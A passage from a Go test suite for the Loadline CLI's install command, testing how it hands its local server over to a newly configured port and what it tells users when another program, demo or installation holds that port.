			got := run(t, "install", "--config-dir", dir, "--yes")

			want := fmt.Sprintf("Moved the Loadline server from port %d to port %d; run loadline open to see its dashboard.\n", old.Port, port)
			if got.code != 0 || !strings.Contains(got.stdout, want) {
				t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
			}
			if n := old.StopsAsked(); n != 1 {
				t.Errorf("the old port's server was asked to stop %d times, want once", n)
			}
		})
	}
}

// After a port change, no server can start on the new port while a demo, or
// a server of another installation, has it. Install looks there before it
// stops the server on the old port, which would leave none running.
func TestInstall_LeavesTheOldPortsServerWhileTheNewPortIsTaken(t *testing.T) {
	const demo, other = "a demo", "another Loadline server, or an earlier version's demo,"
	for _, tc := range []struct {
		name string
		// replaced has install replace the binary too.
		replaced bool
		onNew    func(*servertest.Server)
		// has is how install names what has the new port.
		has string
	}{
		{name: "by a demo", onNew: func(f *servertest.Server) { f.Version, f.Demo = "0.2.0-test", true }, has: demo},
		{name: "by a demo, with a new binary", replaced: true, onNew: func(f *servertest.Server) { f.Version, f.Demo = "0.2.0-test", true }, has: demo},
		{name: "by an earlier version's demo", onNew: named("0.1.1"), has: other},
		{name: "by another installation's server", onNew: func(f *servertest.Server) { f.Version, f.Token = "0.2.0-test", servertest.Token(2) }, has: other},
	} {
		t.Run(tc.name, func(t *testing.T) {
			setVersion(t, "0.2.0-test")
			cli.SetElevated(t, false)
			home, dir := sandbox(t, ownerSettings)
			if !tc.replaced {
				if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
					t.Fatalf("the first install: %s", got.stderr)
				}
			}
			old := servertest.Start(t, servertest.Ours(installToken(t, home)))
			holdHistoryUntilGone(t, home, old)
			onNew := servertest.Start(t, servertest.Ours(installToken(t, home)), tc.onNew)
			writeConfigPort(t, home, onNew.Port)

			assertLeftRunning(t, dir, fmt.Sprintf("Note: %s has the configured port %d, so no server can start there, and the Loadline server on port %d was left running. "+
				"To move it, run loadline stop --port %d, or, if stop says that it belongs to another installation, set another port in the config, "+
				"then run loadline install again.\n",
				tc.has, onNew.Port, old.Port, onNew.Port), old, onNew)
		})
	}
}

// portChangeHome is an installation in a sandbox, on 0.2.0-test with
// settings, whose config now names the free port it returns, while a fake
// server on the port before it holds the history.
func portChangeHome(t *testing.T, settings string) (home, dir string, old *servertest.Server, port int) {
	t.Helper()
	setVersion(t, "0.2.0-test")
	cli.SetElevated(t, false)
	home, dir = sandbox(t, settings)
	if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
		t.Fatalf("the first install: %s", got.stderr)
	}
	old = servertest.Start(t, servertest.Ours(installToken(t, home)))
	holdHistoryUntilGone(t, home, old)
	port = porttest.Free(t)
	writeConfigPort(t, home, port)
	return home, dir, old, port
}

// Another program that answers on the new port keeps it, whatever install
// stops. The move that the config asks for did not happen, so install exits
// 1, but the server on the old port runs on.
func TestInstall_LeavesTheOldPortsServerWhileAnotherProgramHasTheNewPort(t *testing.T) {
	for _, tc := range []struct {
		name, settings, ends string
	}{
		{name: "nothing to write", settings: ownTelemetrySettings, ends: "Already installed.\n"},
		{name: "something to write", settings: ownerSettings, ends: restartNotice + "\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, dir, old, port := portChangeHome(t, tc.settings)
			servertest.ServeOn(t, port, http.NotFound)
			noStarts(t)

			got := run(t, "install", "--config-dir", dir, "--yes")

			want := fmt.Sprintf("loadline: another program has the configured port %d, so no server can start there, and the Loadline server on port %d was left running; "+
				"to move it, stop that program or set another port in the config, then run loadline install again\n", port, old.Port)
			if got.code != 1 || !strings.HasSuffix(got.stderr, want) || !strings.HasSuffix(got.stdout, tc.ends) {
				t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 1, stderr to end %q and stdout %q", got.code, got.stderr, got.stdout, want, tc.ends)
			}
			if n := old.StopsAsked(); n != 0 || !old.Answers() || exited(t, old.Process.PID()) {
				t.Errorf("the old port's server was asked to stop %d times, or no longer runs; want it left running", n)
			}
		})
	}
}

// A demo can take the port while the old server stops, or while the new one
// starts. It answers as a server does, but no session shows up in it, and no
// server can start beside it: install says what it did, and no more.
func TestInstall_SaysThatADemoHasThePortOfTheServerItStopped(t *testing.T) {
	aDemo := func(f *servertest.Server) { f.Version, f.Demo = "0.2.0-test", true }
	for _, tc := range []struct {
		name  string
		setup func(t *testing.T) (dir string, port int)
	}{
		{name: "taken as the old port's server stops", setup: func(t *testing.T) (string, int) {
			t.Helper()
			_, dir, old, port := portChangeHome(t, ownerSettings)
			old.OnStop = func() { fakeAt(t, port, aDemo) }
			noStarts(t)
			return dir, port
		}},
		{name: "taken as an earlier install's server stops", setup: func(t *testing.T) (string, int) {
			t.Helper()
			home, dir, old := installedHome(t, named("0.0.1"), func(f *servertest.Server) { f.Successor, f.SuccessorDemo = "0.2.0-test", true })
			holdHistoryUntilGone(t, home, old)
			noStarts(t)
			return dir, old.Port
		}},
		{name: "taken as the new server starts", setup: func(t *testing.T) (string, int) {
			t.Helper()
			_, dir, _, port := portChangeHome(t, ownerSettings)
			cli.SetServerSpawn(t, func(string, ...string) error {
				fakeAt(t, port, aDemo)
				return nil
			})
			return dir, port
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir, port := tc.setup(t)

			got := run(t, "install", "--config-dir", dir, "--yes")

			want := fmt.Sprintf("loadline: the old server stopped, but a demo now has port %d, so no server can start there; "+
				"run loadline stop, and a running session starts the server\n", port)
			if got.code != 1 || got.stderr != want {
				t.Errorf("install = %d, stderr %q; want 1 and %q", got.code, got.stderr, want)
			}
			for _, claim := range []string{"Moved the Loadline server", "Restarted the Loadline server"} {
				if strings.Contains(got.stdout, claim) {
					t.Errorf("install says %q, though no server runs:\n%s", claim, got.stdout)
				}
			}
		})
	}
}

// What answers once install has started the server need not be that server.
// Install names the version that does, as it does when it started none.
func TestInstall_NamesAnotherVersionThatAnswersInPlaceOfTheServerItStarted(t *testing.T) {
	_, dir, _, port := portChangeHome(t, ownerSettings)
	cli.SetServerSpawn(t, func(string, ...string) error {
		fakeAt(t, port, named("0.0.9"))
		return nil
	})

	got := run(t, "install", "--config-dir", dir, "--yes")

	want := fmt.Sprintf("Stopped the old server, but the server that now answers on port %d runs 0.0.9, not 0.2.0-test; "+
		"run loadline stop, and a running session starts the new one; then reload an open dashboard.\n", port)
	if got.code != 0 || got.stderr != "" || !strings.HasSuffix(got.stdout, want+restartNotice+"\n") {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
	}
}

// Install's advice about what has the new port must lead somewhere: whoever
// follows it gets the server moved. Stop refuses a server of another
// installation, and then the way out is another port.
func TestInstall_MovesTheServerForWhoeverFollowsItsAdvice(t *testing.T) {
	const orAnotherPort = "or, if stop says that it belongs to another installation, set another port in the config, then run loadline install again."
	for _, tc := range []struct {
		name string
		edit func(*servertest.Server)
		// refused says that stop leaves what has the port running.
		refused bool
	}{
		{name: "a demo of 0.1.1", edit: named("0.1.1")},
		{name: "another installation's server", edit: servertest.Ours(servertest.Token(2)), refused: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home, dir, old, port := portChangeHome(t, ownerSettings)
			fakeAt(t, port, servertest.Ours(installToken(t, home)), tc.edit)
			cli.SetServerSpawn(t, func(string, ...string) error {
				fakeAt(t, port, named("0.2.0-test"))
				return nil
			})

			first := run(t, "install", "--config-dir", dir, "--yes")
			stopped := run(t, "stop", "--port", strconv.Itoa(port))
			if refused := stopped.code != 0 && strings.Contains(stopped.stderr, "it belongs to another installation"); refused != tc.refused {
				t.Fatalf("stop = %d, stderr %q; want it refused: %v", stopped.code, stopped.stderr, tc.refused)
			}
			if tc.refused {
				port = porttest.Free(t)
				writeConfigPort(t, home, port)
			}
			again := run(t, "install", "--config-dir", dir, "--yes")

			if !strings.Contains(first.stdout, orAnotherPort) {
				t.Errorf("install did not say %q:\n%s", orAnotherPort, first.stdout)
			}
			want := fmt.Sprintf("Moved the Loadline server from port %d to port %d;", old.Port, port)
			if again.code != 0 || !strings.Contains(again.stdout, want) {
				t.Errorf("install again = %d, stderr %q, stdout:\n%s\nwant 0 and %q", again.code, again.stderr, again.stdout, want)
			}
		})
	}
}

// The same holds for the note about a server that install cannot tell for one
// of its own: stop then stops it, says how to end it, or says that it belongs
// to another installation, for which install's way out is another port.
func TestInstall_LeadsWhoeverFollowsItsNoteOutOfIt(t *testing.T) {
	for _, tc := range []struct {
		name string
		edit func(*servertest.Server)
		code int
		// says is what stop says of the server.
		says string
		// movesAway says that the user then sets another port.
		movesAway bool
	}{
		{name: "a demo of 0.1.1", edit: named("0.1.1"), says: "Stopped the Loadline server on port "},
		{name: "0.1.0's server", edit: servertest.Earlier(http.StatusMethodNotAllowed), code: 1, says: "End it once"},
		{name: "another installation's server", edit: servertest.Ours(servertest.Token(2)), code: 1, says: "it belongs to another installation", movesAway: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home, dir, fake := installedHome(t, named("0.1.1"), tc.edit)
			noStarts(t)

			first := run(t, "install", "--config-dir", dir, "--yes")
			stopped := run(t, "stop")

			if want := unsureNote(fake.Port, fake.Version); !strings.HasSuffix(first.stdout, want) {
				t.Errorf("install did not say %q:\n%s", want, first.stdout)
			}
			if stopped.code != tc.code || !strings.Contains(stopped.stdout+stopped.stderr, tc.says) {
				t.Errorf("stop = %d, stdout %q, stderr %q; want %d and %q", stopped.code, stopped.stdout, stopped.stderr, tc.code, tc.says)
			}
			if !tc.movesAway {
				return
			}
			writeConfigPort(t, home, porttest.Free(t))
			again := run(t, "install", "--config-dir", dir, "--yes")
			if again.code != 0 || again.stderr != "" || strings.Contains(again.stdout, "Note:") || !fake.Answers() {
				t.Errorf("install again = %d, stderr %q, stdout:\n%s\nwant 0, no note, and the other installation's server left running", again.code, again.stderr, again.stdout)
			}
		})
	}
}

// A server that holds the history refuses the token when the token file was
// replaced while it ran. Install and stop leave it running, and no server
// starts on another port either while it does. So install names the process to
// end, and once it has ended nothing keeps the next server from starting.
func TestInstall_LeadsOutOfAServerWhoseTokenFileWasReplaced(t *testing.T) {
	for _, tc := range []struct {
		name string
		// setup returns the server and what the doctor says of it.
		setup func(t *testing.T) (home, dir string, old *servertest.Server, says string)
	}{
		{name: "on the configured port", setup: func(t *testing.T) (string, string, *servertest.Server, string) {
			t.Helper()
			home, dir, old := installedHome(t, named("0.1.1"), servertest.Ours(servertest.Token(2)))
			holdHistoryUntilGone(t, home, old)
			return home, dir, old, "end its process if it is yours, then run loadline install again\n"
		}},
		{name: "on the configured port, with a new binary", setup: func(t *testing.T) (string, string, *servertest.Server, string) {
			t.Helper()
			home, dir, old := installedHome(t, named("0.1.1"), servertest.Ours(servertest.Token(2)))
			holdHistoryUntilGone(t, home, old)
			if err := os.WriteFile(filepath.FromSlash(installedExe(home)), []byte("an earlier loadline"), 0o600); err != nil {
				t.Fatal(err)
			}
			return home, dir, old, "end its process if it is yours, then run loadline install again\n"
		}},
		// Install has the user delete a token file that holds no token.
		{name: "on the configured port, with no token file and a new binary", setup: func(t *testing.T) (string, string, *servertest.Server, string) {
			t.Helper()
			home, dir, old := installedHome(t, named("0.1.1"))
			holdHistoryUntilGone(t, home, old)
			if err := os.Remove(filepath.Join(home, "token")); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.FromSlash(installedExe(home)), []byte("an earlier loadline"), 0o600); err != nil {
				t.Fatal(err)
			}
			return home, dir, old, "run loadline install, which hands the server over or says what to do instead\n"
		}},
		{name: "on the port before a change", setup: func(t *testing.T) (string, string, *servertest.Server, string) {
			t.Helper()
			home, dir, old, port := portChangeHome(t, ownerSettings)
			old.Token = servertest.Token(2)
			return home, dir, old, fmt.Sprintf("run loadline install, which moves it to port %d or says what to do instead\n", port)
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home, dir, old, says := tc.setup(t)
			noStarts(t)

			checked := run(t, "doctor", "--config-dir", dir)
			first := run(t, "install", "--config-dir", dir, "--yes")

			if line := serverLine(t, checked.stdout); !strings.HasSuffix(line+"\n", says) {
				t.Errorf("the doctor's line on the server:\n%s\nwant it to end %q", line, says)
			}
			way := fmt.Sprintf("If it is yours, end its process, %d, then run loadline install again;", old.Process.PID())
			if first.code != 0 || !strings.Contains(first.stdout, way) || strings.Contains(first.stdout+checked.stdout, "set another port") {
				t.Errorf("install = %d, stdout:\n%s\nwant 0, %q and no word of another port", first.code, first.stdout, way)
			}
			if !old.Answers() || exited(t, old.Process.PID()) {
				t.Fatal("the server was stopped, want it left running")
			}

			old.StopAnswering(t.Context())
			old.End()
			lock, err := serverlock.Acquire(t.Context(), filepath.Join(home, "server.lock"), hangBound, nil)
			if err != nil {
				t.Fatalf("the history is still held: %v", err)
			}
			if err := lock.Release(); err != nil {
				t.Fatal(err)
			}
			again := run(t, "install", "--config-dir", dir, "--yes")
			if again.code != 0 || again.stderr != "" || again.stdout != "Already installed.\n" {
				t.Errorf("install again = %d, stderr %q, stdout:\n%s\nwant 0 and nothing left to do", again.code, again.stderr, again.stdout)
			}
		})
	}
}

// A program on the new port that greets whoever connects, or hangs up on what
// it does not know, keeps a server from starting there as one that answers
// does. So the old server is left running: with it stopped, there would be
// none.
func TestInstall_LeavesTheOldServerWhenAProgramOnTheNewPortHangsUpOrGreets(t *testing.T) {
	for name, take := range map[string]func(t *testing.T, listener net.Listener) context.Context{
		"it hangs up without a byte": func(t *testing.T, listener net.Listener) context.Context {
			t.Helper()
			hangUp(t, listener)
			return t.Context()
		},
		"it greets before it is asked": greettest.Unheard,
	} {
		t.Run(name, func(t *testing.T) {
			_, dir, old, port := portChangeHome(t, ownerSettings)
			ctx := take(t, porttest.Listen(t, port))
			noStarts(t)

			got := runIn(ctx, "install", "--config-dir", dir, "--yes")

			want := fmt.Sprintf("loadline: another program has the configured port %d, so no server can start there, and the Loadline server on port %d was left running; "+
				"to move it, stop that program or set another port in the config, then run loadline install again\n", port, old.Port)
			if got.code != 1 || got.stderr != want {
				t.Errorf("install = %d, stderr %q\nwant 1 and %q", got.code, got.stderr, want)
			}
			if n := old.StopsAsked(); n != 0 || !old.Answers() {
				t.Errorf("the old server was asked to stop %d times and answers: %v; want it left running", n, old.Answers())
			}
		})
	}
}

// A port where nothing takes a connection may still take no server: a program
// can have it and not listen, and Windows reserves some. So install tries it
// before it stops the old server, which would leave none running.
func TestInstall_LeavesTheOldServerWhenTheNewPortTakesNone(t *testing.T) {
	_, dir, old, port := portChangeHome(t, ownerSettings)
	// macOS leaves a connection to a port held like this unanswered, and
	// net/http goes on with it once install has given up. It ends when the
	// port is free, so the test waits for that after it has let go of it. A
	// sync.WaitGroup would not do: net/http can add to it during the wait.
	var connecting atomic.Int32
	t.Cleanup(func() {
		daemontest.WaitFor(t, "the connections to the port to end", func() bool { return connecting.Load() == 0 })
	})
	ctx := httptrace.WithClientTrace(t.Context(), &httptrace.ClientTrace{
		ConnectStart: func(string, string) { connecting.Add(1) },
		ConnectDone:  func(string, string, error) { connecting.Add(-1) },
	})
	bindOnly(t, port)
	noStarts(t)

	got := runIn(ctx, "install", "--config-dir", dir, "--yes")

	assertLeftForThePort(t, got, old, port)
}

// Whether a port that a program only connects out from takes a server is for
// the system to say: macOS lets one listen there, Windows and Linux do not.
// Install tries the port as a server would, so it does what the system allows.
func TestInstall_MovesTheServerToAPortAProgramConnectsFromWhereTheSystemAllows(t *testing.T) {
	_, dir, old, port := portChangeHome(t, ownerSettings)
	connectOutFrom(t, port)
	listener, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)))
	allowed := err == nil
	if allowed {
		_ = listener.Close()
	}
	if want := runtime.GOOS == "darwin"; allowed != want {
		t.Fatalf("listening on a port that a program connects from: %v; want it allowed on %s: %t", err, runtime.GOOS, want)
	}
	if !allowed {
		noStarts(t)
		assertLeftForThePort(t, run(t, "install", "--config-dir", dir, "--yes"), old, port)
		return
	}
	cli.SetServerSpawn(t, func(string, ...string) error {
		fakeAt(t, port, named("0.2.0-test"))
		return nil
	})

	got := run(t, "install", "--config-dir", dir, "--yes")

	want := fmt.Sprintf("Moved the Loadline server from port %d to port %d; run loadline open to see its dashboard.\n", old.Port, port)
	if got.code != 0 || got.stderr != "" || !strings.Contains(got.stdout, want) {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
	}
	if n := old.StopsAsked(); n != 1 {
		t.Errorf("the old server was asked to stop %d times, want once", n)
	}
}

// assertLeftForThePort fails the test unless install, which ended as got, left
// old running because port, the configured one, takes no server.
func assertLeftForThePort(t *testing.T, got result, old *servertest.Server, port int) {
	t.Helper()
	want := fmt.Sprintf("loadline: another program has the configured port %d, so no server can start there, and the Loadline server on port %d was left running; "+
		"to move it, set another port in the config, then run loadline install again\n", port, old.Port)
	if got.code != 1 || got.stderr != want {
		t.Errorf("install = %d, stderr %q\nwant 1 and %q", got.code, got.stderr, want)
	}
	if n := old.StopsAsked(); n != 0 || !old.Answers() {
		t.Errorf("the old server was asked to stop %d times and answers: %t; want it left running", n, old.Answers())
	}
}

// A session may start a server on the new port between install's question
// and its try at the port. That server waits for the history, so the try
// fails, and the old server is moved as when the other had been there before.
func TestInstall_MovesTheServerWhenAnotherStartsWaitingOnTheNewPort(t *testing.T) {
	_, dir, old, port := portChangeHome(t, ownerSettings)
	address := net.JoinHostPort("127.0.0.1", strconv.Itoa(port))
	var waiting net.Listener
	wait := sync.OnceFunc(func() {
		listener, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp", address)
		if err != nil {
			t.Errorf("listen on the new port: %v", err)
			return
		}
		t.Cleanup(func() { _ = listener.Close() })
		waiting = listener
	})
	ctx := httptrace.WithClientTrace(t.Context(), &httptrace.ClientTrace{
		ConnectDone: func(_, asked string, err error) {
			if asked == address && err != nil {
				wait()
			}
		},
	})
	cli.SetServerSpawn(t, func(string, ...string) error {
		_ = waiting.Close()
		fakeAt(t, port, named("0.2.0-test"))
		return nil
	})

	got := runIn(ctx, "install", "--config-dir", dir, "--yes")

	want := fmt.Sprintf("Moved the Loadline server from port %d to port %d; run loadline open to see its dashboard.\n", old.Port, port)
	if got.code != 0 || got.stderr != "" || !strings.Contains(got.stdout, want) {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
	}
}

// Ctrl+C ends every question to a server, so silence after it tells nothing
// of the server that has the history.
func TestInstall_InterruptedWhileItAsksCallsNoServerSilent(t *testing.T) {
	_, dir, old, port := portChangeHome(t, ownerSettings)
	noStarts(t)
	ctx, interrupt := context.WithCancel(t.Context())
	defer interrupt()
	servertest.ServeOn(t, port, func(_ http.ResponseWriter, r *http.Request) {
		interrupt()
		<-r.Context().Done()
	})

	got := runIn(ctx, "install", "--config-dir", dir, "--yes")

	if want := interruptedBeforeHandOver(old.Port); got.code != 1 || got.stderr != want {
		t.Errorf("install = %d, stderr %q\nwant 1 and %q", got.code, got.stderr, want)
	}
	if n := old.StopsAsked(); n != 0 || !old.Answers() {
		t.Errorf("the old server was asked to stop %d times and answers: %t; want it left running", n, old.Answers())
	}
}

// A server that holds the history but does not answer cannot be asked to
// stop, and none starts beside it. Install names its process, and says what to
// do. What the doctor and stop say of it leads there, and not round in a
// circle.
func TestInstall_NamesAServerThatHoldsTheHistoryButDoesNotAnswer(t *testing.T) {
	says := func(port int) string {
		return fmt.Sprintf("loadline: the Loadline server on port %d holds the data directory but does not answer, so no other server can start. "+
			"It may be starting or stopping: run loadline install again in a moment. If it still does not answer then, end its process, %d, and run loadline install again\n",
			port, os.Getpid())
	}
	for _, tc := range []struct {
		name string
		// listens says the server has its port, and takes connections.
		listens bool
		// onPort says that is the configured port, and that install has a new
		// binary, which such a server does not run.
		onPort bool
		// homeless says there is no home directory to start a server in.
		homeless bool
	}{
		{name: "it listens on the port before a change", listens: true},
		{name: "nothing listens on the port before a change"},
		{name: "it runs an earlier binary on the configured port", onPort: true},
		{name: "it runs an earlier binary and listens on the configured port", listens: true, onPort: true},
		{name: "there is no home directory either", homeless: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			setVersion(t, "0.2.0-test")
			cli.SetElevated(t, false)
			home, dir := sandbox(t, ownerSettings)
			if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
				t.Fatalf("the first install: %s", got.stderr)
			}
			port, configured := porttest.Free(t), porttest.Free(t)
			if tc.onPort {
				configured = port
				if err := os.WriteFile(filepath.FromSlash(installedExe(home)), []byte("an earlier loadline"), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			writeConfigPort(t, home, configured)
			if tc.listens {
				porttest.Listen(t, port)
			}
			holdLock(t, home, serverlock.Holder{Port: port, PID: os.Getpid()})
			noStarts(t)
			if tc.homeless {
				_ = noHomeDir(t)
			}

			line := serverLine(t, run(t, "doctor", "--config-dir", dir).stdout)
			got := run(t, "install", "--config-dir", dir, "--yes")
			stop := run(t, "stop", "--port", strconv.Itoa(port))

			if want := says(port); got.code != 1 || got.stderr != want {
				t.Errorf("install = %d, stderr %q\nwant 1 and %q", got.code, got.stderr, want)
			}
			if want := fmt.Sprintf("run loadline install, which moves it to port %d or says what to do instead", configured); !tc.onPort && !strings.HasSuffix(line, want) {
				t.Errorf("the doctor's line on the server:\n%s\nwant it to end %q", line, want)
			}
			if stop.code != 0 || stop.stdout != noAnswer(port, os.Getpid()) {
				t.Errorf("stop = %d, stdout:\n%s\nwant 0 and:\n%s", stop.code, stop.stdout, noAnswer(port, os.Getpid()))
			}
		})
	}
}

// A server that lets go of the history while install asks it to stop is no
// longer in the way, and neither is it when another has taken over meanwhile.
func TestInstall_NamesNoServerThatLetGoOfTheHistoryWhileItWasAsked(t *testing.T) {
	for name, next := range map[string]*serverlock.Holder{
		"no server holds it":     nil,
		"another server does so": {Port: 4242, PID: os.Getppid()},
	} {
		t.Run(name, func(t *testing.T) {
			setVersion(t, "0.2.0-test")
			cli.SetElevated(t, false)
			home, dir := sandbox(t, ownerSettings)
			if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
				t.Fatalf("the first install: %s", got.stderr)
			}
			port := porttest.Free(t)
			letGo := holdLock(t, home, serverlock.Holder{Port: port, PID: os.Getpid()})
			handOn := func() {
				letGo()
				if next != nil {
					holdLock(t, home, *next)
				}
			}
			servertest.ServeOn(t, port, func(w http.ResponseWriter, _ *http.Request) {
				handOn()
				w.WriteHeader(http.StatusServiceUnavailable)
			})
			writeConfigPort(t, home, porttest.Free(t))
			noStarts(t)

			got := run(t, "install", "--config-dir", dir, "--yes")

			if got.code != 0 || got.stderr != "" {
				t.Errorf("install = %d, stderr %q; want 0 and nothing", got.code, got.stderr)
			}
		})
	}
}

// Without a server on another port there is none to move, and another program
// on the configured port is not install's to report.
func TestInstall_SaysNothingOfAnotherProgramOnThePortWithoutAServerToMove(t *testing.T) {
	for name, installedBefore := range map[string]bool{"already installed": true, "a first install": false} {
		t.Run(name, func(t *testing.T) {
			setVersion(t, "0.2.0-test")
			cli.SetElevated(t, false)
			home, dir := sandbox(t, ownerSettings)
			port := porttest.Free(t)
			writeConfigPort(t, home, port)
			ends := restartNotice + "\n"
			if installedBefore {
				ends = "Already installed.\n"
				if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
					t.Fatalf("the first install: %s", got.stderr)
				}
			}
			servertest.ServeOn(t, port, http.NotFound)
			noStarts(t)

			got := run(t, "install", "--config-dir", dir, "--yes")

			if got.code != 0 || got.stderr != "" || !strings.HasSuffix(got.stdout, ends) || strings.Contains(got.stdout, "another program") {
				t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0, no stderr, no other program named and stdout to end %q", got.code, got.stderr, got.stdout, ends)
			}
		})
	}
}

// What has the new port and says nothing may be a server that a hook started
// there, which waits for the history and answers once it has it. Install
// moves the server as it does to a free port.
func TestInstall_MovesTheServerWhileTheNewPortIsTakenButSilent(t *testing.T) {
	_, dir, old, port := portChangeHome(t, ownerSettings)
	silent := porttest.Listen(t, port)
	cli.SetServerSpawn(t, func(string, ...string) error {
		_ = silent.Close()
		fakeAt(t, port, named("0.2.0-test"))
		return nil
	})

	got := run(t, "install", "--config-dir", dir, "--yes")

	want := fmt.Sprintf("Moved the Loadline server from port %d to port %d; run loadline open to see its dashboard.\n", old.Port, port)
	if got.code != 0 || got.stderr != "" || !strings.Contains(got.stdout, want) {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
	}
	if n := old.StopsAsked(); n != 1 {
		t.Errorf("the old port's server was asked to stop %d times, want once", n)
	}
}

// By the time the hand-over fails, the settings and the binary are in
// place: install says what happened and what to run, and exits 1.
func TestInstall_SaysWhatToDoWhenTheHandOverFails(t *testing.T) {
	for _, tc := range []struct {
		name  string
		edit  func(*servertest.Server)
		spawn func(string, ...string) error
		// stopWait, when set, shortens install's wait for the old server, which
		// then runs out. Without it, install waits until that server's process
		// is gone, however long a busy computer takes to end it.
		stopWait time.Duration
		says     string
	}{
		{
			name:     "the old server runs on",
			edit:     func(f *servertest.Server) { f.KeepsProcess = true },
			stopWait: 100 * time.Millisecond,
			says:     "still runs after 100ms; once it has stopped, run loadline open\n",
		},
		{
			name: "the old server fails the request",
			edit: func(f *servertest.Server) { f.Refuse = http.StatusInternalServerError },
			says: "500 Internal Server Error; run loadline open\n",
		},
		{
			name:  "the new server does not start",
			edit:  func(*servertest.Server) {},
			spawn: func(string, ...string) error { return errors.New("no such file") },
			says:  "the old server stopped, but the new one did not start: start the server: no such file; run loadline open\n",
		},
		{
			name:  "the new server does not answer",
			edit:  func(*servertest.Server) {},
			spawn: func(string, ...string) error { return nil },
			says:  "the old server stopped, but the new one did not start: the server started on port %d did not answer within 100ms; run loadline open\n",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if tc.stopWait != 0 {
				cli.SetStopWait(t, tc.stopWait)
			}
			cli.SetHandoverStartWait(t, 100*time.Millisecond)
			home, dir, fake := handOverHome(t, tc.edit)
			says := tc.says
			if strings.Contains(says, "%d") {
				says = fmt.Sprintf(says, fake.Port)
			}
			if tc.spawn != nil {
				cli.SetServerSpawn(t, tc.spawn)
			} else {
				noStarts(t)
			}

			got := run(t, "install", "--config-dir", dir, "--yes")

			if got.code != 1 || !strings.HasPrefix(got.stderr, "loadline: ") || !strings.HasSuffix(got.stderr, says) ||
				strings.Count(got.stderr, "run loadline") != 1 {
				t.Errorf("install = %d, stderr %q; want 1 and an error that ends %q, with that one hint", got.code, got.stderr, says)
			}
			if !strings.HasSuffix(got.stdout, restartNotice+"\n") {
				t.Errorf("stdout does not end with the restart notice:\n%s", got.stdout)
			}
			if _, err := os.Stat(filepath.FromSlash(installedExe(home))); err != nil || !gjson.Get(readSettings(t, dir), "hooks.SessionStart").Exists() {
				t.Errorf("the settings or the binary are not in place (%v)", err)
			}
		})
	}
}

// When the new server does not start while another program has the port,
// loadline open fails the same way, so install says what makes way. A server
// that is only slow to start has the port too, and says as little, but it
// holds the history, or waits for it, and loadline open finds it.
func TestInstall_SaysWhatMakesWayWhenAnotherProgramHasThePort(t *testing.T) {
	silent := func(t *testing.T, port int) {
		t.Helper()
		porttest.Listen(t, port)
	}
	const (
		open    = "run loadline open"
		makeWay = "another program has the configured port %d: stop that program or set another port in the config, then run loadline install again"
	)
	for _, tc := range []struct {
		name string
		// before takes the port before install runs, and spawned once the old
		// server has stopped, in place of the new one.
		before  func(t *testing.T, port int)
		spawned func(t *testing.T, home string, port int)
		says    string
	}{
		{name: "a program that says nothing", before: silent, says: makeWay},
		{name: "a program that hangs up, there since the old server stopped", spawned: func(t *testing.T, _ string, port int) {
			t.Helper()
			hangUp(t, porttest.Listen(t, port))
		}, says: makeWay},
		{name: "a server that is slow to load the history", spawned: func(t *testing.T, home string, port int) {
			t.Helper()
			silent(t, port)
			holdLock(t, home, serverlock.Holder{Port: port, PID: os.Getpid()})
		}, says: open},
		{name: "a server that answers just too late", spawned: func(t *testing.T, _ string, port int) {
			t.Helper()
			var asked atomic.Bool
			servertest.ServeOn(t, port, func(w http.ResponseWriter, r *http.Request) {
				// The first question, which install's wait for the server cuts
				// short. On a busy computer that wait can be over before it
				// asks, and then the first question is the one after it.
				if asked.CompareAndSwap(false, true) {
					select {
					case <-r.Context().Done():
						return
					case <-time.After(time.Second):
					}
				}
				_, _ = io.WriteString(w, `{"app":"loadline","version":"0.2.0-test"}`)
			})
		}, says: open},
		{name: "a slow one whose file system takes no lock", spawned: func(t *testing.T, _ string, port int) {
			t.Helper()
			silent(t, port)
			cli.LocksUnsupported(t)
		}, says: open},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home, dir, old, port := portChangeHome(t, ownerSettings)
			cli.SetHandoverStartWait(t, 100*time.Millisecond)
			if tc.before != nil {
				tc.before(t, port)
			}
			cli.SetServerSpawn(t, func(string, ...string) error {
				if tc.spawned != nil {
					tc.spawned(t, home, port)
				}
				return nil
			})

			got := run(t, "install", "--config-dir", dir, "--yes")

			says := tc.says
			if strings.Contains(says, "%d") {
				says = fmt.Sprintf(says, port)
			}
			want := fmt.Sprintf("loadline: the old server stopped, but the new one did not start: the server started on port %d did not answer within 100ms; %s\n", port, says)
			if got.code != 1 || got.stderr != want {
				t.Errorf("install = %d, stderr %q\nwant 1 and %q", got.code, got.stderr, want)
			}
			if n := old.StopsAsked(); n != 1 {
				t.Errorf("the old server was asked to stop %d times, want once", n)
			}
			// The next server takes the lock, so install must have let go of it.
			if tc.says == makeWay {
				holdLock(t, home, serverlock.Holder{Port: port, PID: os.Getpid()})
			}
		})
	}
}

// A server the user started with serve --port runs on the port they chose,
